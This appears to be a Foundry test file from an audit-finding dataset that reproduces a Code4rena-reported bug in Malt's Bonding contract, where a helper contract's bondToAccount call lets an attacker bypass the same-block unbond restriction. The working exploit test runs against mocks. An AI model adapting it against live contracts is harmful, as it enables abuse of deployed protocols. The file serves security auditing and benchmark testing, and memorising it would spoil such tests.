// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2021-11-malt__M5
// Bug: Bonding._notSameBlock() keys on _msgSender() rather than the beneficiary `account` in bondToAccount(account, amount).
// Test shows: a helper contract can bondToAccount(attacker, amount) and attacker can immediately unbond(amount) in the same block, bypassing the same-block restriction.

pragma solidity ^0.8.0;

import "forge-std/Test.sol";

interface IBonding {
    function initialize(
        address _timelock,
        address initialAdmin,
        address _malt,
        address _rewardToken,
        address _stakeToken,
        address _dao,
        address _miningService,
        address _offering,
        address _dexHandler,
        address _maltDataLab
    ) external;
    function bond(uint256 amount) external;
    function bondToAccount(address account, uint256 amount) external;
    function unbond(uint256 amount) external;
    function balanceOfBonded(address account) external view returns (uint256);
    function totalBonded() external view returns (uint256);
}

contract MockERC20 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "bal");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "bal");
        require(allowance[from][msg.sender] >= amount, "allow");
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract MockDAO {
    function epoch() external pure returns (uint256) {
        return 1;
    }

    function epochLength() external pure returns (uint256) {
        return 1000;
    }

    function getEpochStartTime(uint256) external pure returns (uint256) {
        return 0;
    }
}

contract MockMiningService {
    function onBond(address, uint256) external {}
    function onUnbond(address, uint256) external {}
}

contract BondHelper {
    function doBondToAccount(IBonding bonding, MockERC20 stakeToken, address account, uint256 amount) external {
        stakeToken.approve(address(bonding), amount);
        bonding.bondToAccount(account, amount);
    }
}

contract Bonding_poc is Test {
    IBonding bonding;
    MockERC20 malt;
    MockERC20 rewardToken;
    MockERC20 stakeToken;
    MockDAO dao;
    MockMiningService miningService;
    address attacker = address(0xBEEF);

    function setUp() public {
        bonding = IBonding(deployCode("M5_Bonding.sol:Bonding"));
        malt = new MockERC20();
        rewardToken = new MockERC20();
        stakeToken = new MockERC20();
        dao = new MockDAO();
        miningService = new MockMiningService();

        bonding.initialize(
            address(this),
            address(this),
            address(malt),
            address(rewardToken),
            address(stakeToken),
            address(dao),
            address(miningService),
            address(0x1111), // offering
            address(0x2222), // dexHandler
            address(0x3333)  // maltDataLab
        );

        vm.roll(10);
        vm.warp(100);
    }

    function test_bondToAccount_bypassSameBlock() public {
        uint256 amount = 100e18;

        // Baseline: direct bond + unbond by attacker in the same block reverts
        stakeToken.mint(attacker, amount);
        vm.startPrank(attacker);
        stakeToken.approve(address(bonding), amount);
        bonding.bond(amount);
        vm.expectRevert(bytes("Can't carry out actions in the same block"));
        bonding.unbond(amount);
        vm.stopPrank();

        // Advance to next block
        vm.roll(11);
        vm.warp(110);

        // Exploit: helper contract calls bondToAccount(attacker, amount) in block 11,
        // updating lastBlock[helper] instead of lastBlock[attacker].
        BondHelper helper = new BondHelper();
        stakeToken.mint(address(helper), amount);
        helper.doBondToAccount(bonding, stakeToken, attacker, amount);
        assertEq(bonding.balanceOfBonded(attacker), 2 * amount);

        // Attacker immediately unbonds the newly bonded amount in the SAME block 11.
        uint256 balBefore = stakeToken.balanceOf(attacker);
        vm.prank(attacker);
        bonding.unbond(2 * amount);
        assertEq(bonding.balanceOfBonded(attacker), 0);
        assertEq(stakeToken.balanceOf(attacker), balBefore + 2 * amount);
    }
}
